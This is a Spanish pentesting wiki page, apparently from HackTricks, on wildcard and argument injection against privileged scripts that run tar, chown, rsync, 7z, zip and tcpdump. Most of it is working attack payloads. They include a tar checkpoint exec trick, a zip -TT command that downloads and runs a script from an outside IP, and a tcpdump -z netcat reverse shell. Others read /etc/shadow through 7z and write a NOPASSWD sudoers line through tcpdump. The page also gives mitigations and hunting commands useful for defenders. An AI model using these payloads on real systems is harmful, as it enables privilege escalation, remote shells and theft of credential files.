# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Trucos con comodines

{{#include ../../banners/hacktricks-training.md}}

> La **inyección de argumentos** mediante comodines (también llamados *glob*) ocurre cuando un script con privilegios ejecuta un binario de Unix como `tar`, `chown`, `rsync`, `zip`, `7z`, … con un comodín sin comillas como `*`.  
> Como el intérprete de comandos expande el comodín **antes** de ejecutar el binario, un atacante que pueda crear archivos en el directorio de trabajo puede crear nombres de archivo que empiecen por `-` para que se interpreten como **opciones en lugar de datos**, lo que permite introducir sigilosamente opciones arbitrarias o incluso comandos.<sup>[[6]](#references)</sup>
> Esta página reúne primitivas útiles e investigaciones recientes hasta 2026.

Para descubrir tareas con privilegios, consulta [cron y los temporizadores de systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Para conocer la exposición de rsync específica de los demonios, consulta [pruebas de penetración de rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## <span class="translation-source-anchor" id="chown--chmod"></span>cambiar propietario / cambiar permisos

Puedes **copiar el propietario/grupo o los bits de permisos de un archivo de referencia** abusando de la opción `--reference` cuando un comodín expande un nombre de archivo que parece una opción.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Cuando root ejecute después algo como:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

La expansión de `--reference=.drf.php` prevalece sobre el propietario/modo explícito, haciendo que los archivos coincidentes hereden los metadatos de `.drf.php` (y, con la configuración anterior, permitiendo que el atacante escriba en ellos).<sup>[[6]](#references)</sup>

Revisa todo el auxiliar con privilegios, no solo su línea `chown`. Un cambio de propietario puede borrar los bits set-user-ID o set-group-ID; [POSIX deja el caso con privilegios definido por la implementación](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Un `chmod` posterior dentro de la misma tarea puede restaurar esos bits en los archivos seleccionados previamente y cambiar el resultado. Confirma el orden real de los comandos, el directorio modificable del comodín, el comportamiento del archivo afectado y de los enlaces, el propietario y el modo resultantes, y si el sistema de archivos respeta set-user-ID antes de considerar esto una vía de ejecución con privilegios. Si no se puede leer el auxiliar, esos pasos se desconocen.

*PoC y herramienta*: [`wildpwn`](https://github.com/localh0t/wildpwn) (ataque combinado).<sup>[[7]](#references)</sup>
Consulta también el clásico artículo de DefenseCode para más detalles.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` en un script con privilegios

Revisa los scripts ejecutados por root que copian desde el directorio de trabajo elegido por quien los invoca mediante un comodín simple, como `cp .version * /etc/app/staged/`, si un usuario con menos privilegios puede crear nombres de archivo allí. GNU `cp` puede interpretar como opción un nombre de archivo que empiece por guion y que se haya expandido desde `*`. Su opción `--preserve=mode` puede conservar los bits de modo del origen en una copia nueva, y `--target-directory` puede cambiar el destino de la copia. Para verificar cualquiera de estos efectos es necesario conocer la rama exacta del script, el estado del destino, los privilegios efectivos, la política del sistema de archivos y el comportamiento de GNU `cp`; el texto de una regla sudo o de un script por sí solo no demuestra una escalada. Anteponer `./` a los operandos o terminar el análisis de opciones con `--` evita que GNU `cp` interprete así los nombres que empiezan por guion ([preguntas frecuentes de GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [manual de `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Ejecuta comandos arbitrarios abusando de la función de **puntos de control** de GNU tar y sus acciones asociadas.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Una vez que root ejecuta, por ejemplo, `tar -czf /root/backup.tgz *`, `shell.sh` se ejecuta como root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Advertencia sobre la sobrescritura del compresor de bsdtar/macOS

El `tar` predeterminado en las versiones recientes de macOS (basado en `libarchive`) *no* ofrece la interfaz `--checkpoint` de GNU tar, pero bsdtar documenta **--use-compress-program** para seleccionar un compresor externo.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Cuando un script con privilegios ejecuta `tar -cf backup.tar *`, esto selecciona `sh` mediante el `PATH` de la víctima y bsdtar lo inicia como compresor.<sup>[[11]](#references)</sup> Esto demuestra la inyección de opciones, pero por sí sola no constituye un mecanismo fiable para ejecutar comandos arbitrarios: un nombre de archivo creado mediante expansión de comodines no puede contener `/`, y bsdtar proporciona datos del archivo en lugar de un comando de shell elegido por el atacante. La ejecución de código también requiere un ejecutable controlable que se resuelva mediante `PATH` u otro canal de argumentos que permita especificar un programa útil.

---

## rsync

`rsync` permite sustituir el shell remoto o el binario remoto mediante opciones de línea de comandos como `-e` y `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Si después root archiva el directorio con `rsync -az * backup:/srv/`, la opción inyectada puede ejecutar un shell mediante el mecanismo de shell remoto.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (modo `rsync`).

---

## 7-Zip / 7z / 7za

Incluso cuando el script con privilegios antepone *por precaución* `--` al comodín (para detener el análisis de opciones), la interfaz de línea de comandos de 7-Zip acepta **archivos de lista de archivos** si se antepone `@` al nombre del archivo. Si se combina con un enlace simbólico, esto permite *exfiltrar archivos arbitrarios*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Si root ejecuta algo como:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip intentará leer `root.txt` (→ `/etc/shadow`) como una lista de archivos y abortará, **imprimiendo el contenido en stderr**.<sup>[[13]](#references)</sup>

Esto funciona incluso con `-- *`, porque la interfaz de línea de comandos de 7-Zip acepta explícitamente tanto nombres de archivo normales como `@listfiles` como entradas posicionales, por lo que un nombre literal como `@root.txt` sigue recibiendo un tratamiento especial.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Inyección del nombre del archivo en `zip -T` de Info-ZIP

Existe otro punto vulnerable cuando un envoltorio con privilegios **prueba un archivo con nombre elegido por un atacante** con `zip -T`, incluso si pasa ese nombre como un único argumento entre comillas y nunca expande `*`. Las compilaciones Unix de Info-ZIP afectadas interpolan la ruta del archivo en el comando utilizado para invocar el programa de prueba. Los metacaracteres de shell en el **nombre de archivo** del archivo, no en una entrada del archivo ni en una opción `-TT` inyectada, pueden entonces ejecutarse con la identidad del envoltorio.<sup>[[19]](#references)[[20]](#references)</sup>

Comprueba el estado de los parches del paquete instalado: Debian corrigió esto en `zip` 3.0-16, y las adaptaciones retroportadas de los proveedores pueden usar una versión distinta. La compilación de `zip` de macOS no estaba afectada según el informe original.<sup>[[19]](#references)[[21]](#references)</sup>

En un directorio de prueba desechable con una compilación afectada, esta prueba inocua crea un archivo cuyo nombre literal contiene sintaxis de shell y luego pide a `zip -T` que lo pruebe. El archivo marcador demuestra que un shell interpretó el comando del programa de prueba; **no** requiere controlar el contenido del archivo más allá de crear un archivo válido.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Nombres de archivo de miembros que parecen opciones

Hay otras dos primitivas prácticas cuando una aplicación pasa nombres de archivo controlados por el usuario a `zip` (ya sea mediante un comodín o enumerando nombres sin `--`). Estas requieren controlar los argumentos que se pasan como *miembros* , en lugar de la ruta del archivo comprimido.<sup>[[2]](#references)[[3]](#references)</sup>

- Ejecución remota de código mediante el hook de prueba: `-T` habilita «probar archivo» y `-TT <cmd>` reemplaza el programa de prueba por uno arbitrario (forma larga: `--unzip-command <cmd>`). Si puedes inyectar nombres de archivo que empiecen por `-`, divide las opciones entre nombres de archivo distintos para que funcione el análisis de opciones cortas.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Notas
- NO intentes usar un solo nombre de archivo como `'-T -TT <cmd>'`: las opciones cortas se analizan carácter por carácter y fallará. Usa tokens separados, como se muestra.<sup>[[3]](#references)</sup>
- Si la aplicación elimina las barras de los nombres de archivo, descarga desde un host/IP sin ruta (ruta predeterminada `/index.html`) y guarda el archivo localmente con `-O`; luego, ejecútalo.<sup>[[3]](#references)</sup>
- Puedes depurar el análisis con `-sc` (mostrar los argumentos procesados) o `-h2` (más ayuda) para entender cómo se consumen tus tokens.<sup>[[3]](#references)</sup>

Ejemplo (comportamiento local en zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Exfiltración/fuga de datos: si la capa web muestra la salida estándar o de error de `zip` (algo habitual en envoltorios ingenuos), las opciones inyectadas, como `--help`, o los errores provocados por opciones incorrectas aparecerán en la respuesta HTTP, lo que confirma la inyección de línea de comandos y ayuda a ajustar la carga útil.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Otros candidatos a inyección de opciones

Cuando un envoltorio con privilegios expande un directorio modificable mediante un comodín, conviene revisar estos hooks de opciones documentados.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binario | Opción que se puede explotar | Efecto |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Pasar una cadena de comandos a un shell |
| `git`   | `-c core.sshCommand=<cmd>` | Usar `<cmd>` en lugar de SSH para hacer fetch/push de Git |
| `scp`   | `-S <program>` | Usar un programa de conexión alternativo compatible con SSH |

Estas primitivas son comprobaciones útiles, además de los clásicos *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Cómo buscar envoltorios y tareas vulnerables

Los estudios de casos recientes y las guías de detección muestran que la inyección mediante comodines/argv ya no es solo un problema de **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> La misma clase de error sigue apareciendo en:

- funciones web que «descargan todo como zip/tar» desde directorios de carga controlados por un atacante
- shells de depuración de proveedores o dispositivos que exponen un envoltorio de **tcpdump** con campos de nombre de archivo/filtro controlados por un atacante
- tareas de copia de seguridad o rotación que ejecutan `tar`, `rsync`, `7z`, `zip`, `chown` o `chmod` en directorios modificables

Comandos útiles para el triaje (la invocación de `pspy` usa las opciones documentadas para eventos de procesos/archivos y para el intervalo).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Heurísticas rápidas:

- `-- *` es una buena solución para muchas herramientas de GNU, pero **no** para `7z`/`7za`, porque `@listfiles` se analizan por separado.<sup>[[13]](#references)</sup>
- Para `zip`, busca envoltorios que enumeren directamente nombres de archivo controlados por el usuario; la separación de opciones cortas (`-T` + `-TT <cmd>`) sigue funcionando incluso sin un comodín de shell.<sup>[[2]](#references)[[3]](#references)</sup>
- Para `tcpdump`, presta especial atención a los envoltorios que permiten controlar los **nombres de los archivos de salida**, la **configuración de rotación** o los argumentos de **reproducción de archivos de captura** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Ganchos de rotación de tcpdump (-G/-W/-z): ejecución remota de código mediante inyección en argv en envoltorios

Cuando un shell restringido o un envoltorio del proveedor construye una línea de comandos de `tcpdump` concatenando campos controlados por el usuario (por ejemplo, un parámetro de «nombre de archivo») sin comillas ni validación estrictas, puedes introducir opciones adicionales de `tcpdump`. La combinación de `-G` (rotación basada en el tiempo), `-W` (limita el número de archivos) y `-z <cmd>` (comando posterior a la rotación) permite ejecutar comandos arbitrarios como el usuario que ejecuta tcpdump (a menudo, root en dispositivos).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Puedes influir en `argv` que se pasa a `tcpdump` (por ejemplo, mediante un envoltorio como `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- El envoltorio no depura los espacios ni los tokens del campo del nombre de archivo que empiezan por `-`.<sup>[[4]](#references)</sup>

PoC clásico (ejecuta un script de shell inverso desde una ruta con permisos de escritura).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` rota cada segundo, y `-W 1` se detiene tras un archivo rotado; la captura debe recibir un paquete coincidente antes de la rotación.<sup>[[18]](#references)</sup>
- `-z <cmd>` ejecuta el comando posterior a la rotación una vez por cada rotación y pasa como argumento la ruta del archivo de captura cerrado; asegúrate de que el manejo de argumentos del script/intérprete sea compatible con tu carga útil.<sup>[[18]](#references)</sup>

Variantes sin medios extraíbles:

- Si tienes cualquier otro medio para escribir archivos (por ejemplo, un envoltorio de comandos independiente que permita la redirección de salida), coloca tu script en una ruta conocida y activa `-z /path/script.sh`; si es necesario, haz que el propio script invoque `/bin/sh`.<sup>[[18]](#references)</sup>
- Si un envoltorio del proveedor te permite elegir la ruta de rotación, audita ese control de ruta únicamente junto con un comando posterior a la rotación que interprete el argumento del archivo de captura; el control de ruta por sí solo no ejecuta el contenido del archivo.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump con comodines o argumentos adicionales → escritura/lectura arbitraria y acceso a root

Antipatrón de sudoers de ejemplo:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

La regla deja disponibles varias opciones del analizador documentado de tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- El comodín `*` y los patrones permisivos solo restringen el primer argumento `-w`. `tcpdump` acepta varias opciones `-w`; prevalece la última.<sup>[[3]](#references)[[18]](#references)</sup>
- La regla no fija otras opciones, por lo que se permiten `-Z`, `-r`, `-V`, etc.<sup>[[3]](#references)[[18]](#references)</sup>

A continuación se documentan las primitivas pertinentes.<sup>[[3]](#references)[[18]](#references)</sup>
- Sobrescribir la ruta de destino con un segundo `-w` (el primero solo satisface sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Usar recorrido de rutas dentro del primer `-w` para salir del árbol restringido.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Forzar la propiedad de los archivos de salida con `-Z root` (crea archivos propiedad de root en cualquier ubicación).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Escritura estructurada en PCAP reproduciendo una captura diseñada mediante `-r`. La salida de `-w` incluye encabezados binarios PCAP, por lo que **no** permite una escritura arbitraria general de bytes exactos. Un consumidor de texto como sudoers podría aceptar una línea de carga útil posterior aunque rechace el encabezado por sintaxis no válida; verifica el comportamiento de ese consumidor antes de depender de la escritura.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Reproducir un PCAP con una línea de sudoers incrustada</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Lectura arbitraria de archivos/fuga de secretos con `-V <file>` (interpreta una lista de archivos de captura). Los diagnósticos de error suelen repetir líneas y filtrar contenido.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: inyección de argumentos de Zip para RCE + escalada de privilegios por una configuración incorrecta de sudo en tcpdump](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - cadena completa de explotación](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - posible shell detectada mediante inyección de comodines](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Regreso al futuro: los comodines de Unix desatados (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [Invocación de `chown` de GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [Invocación de `chmod` de GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [Puntos de control de GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [Manual de bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [Manual de rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [Sintaxis de la línea de comandos de 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [Manual de flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [Manual de `scp` de OpenBSD](https://man.openbsd.org/scp)
- [18] [Manual de tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - inyección de comandos mediante la opción test de Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - divulgación de la inyección de comandos mediante la opción test de Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - solución a la inyección de comandos de Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
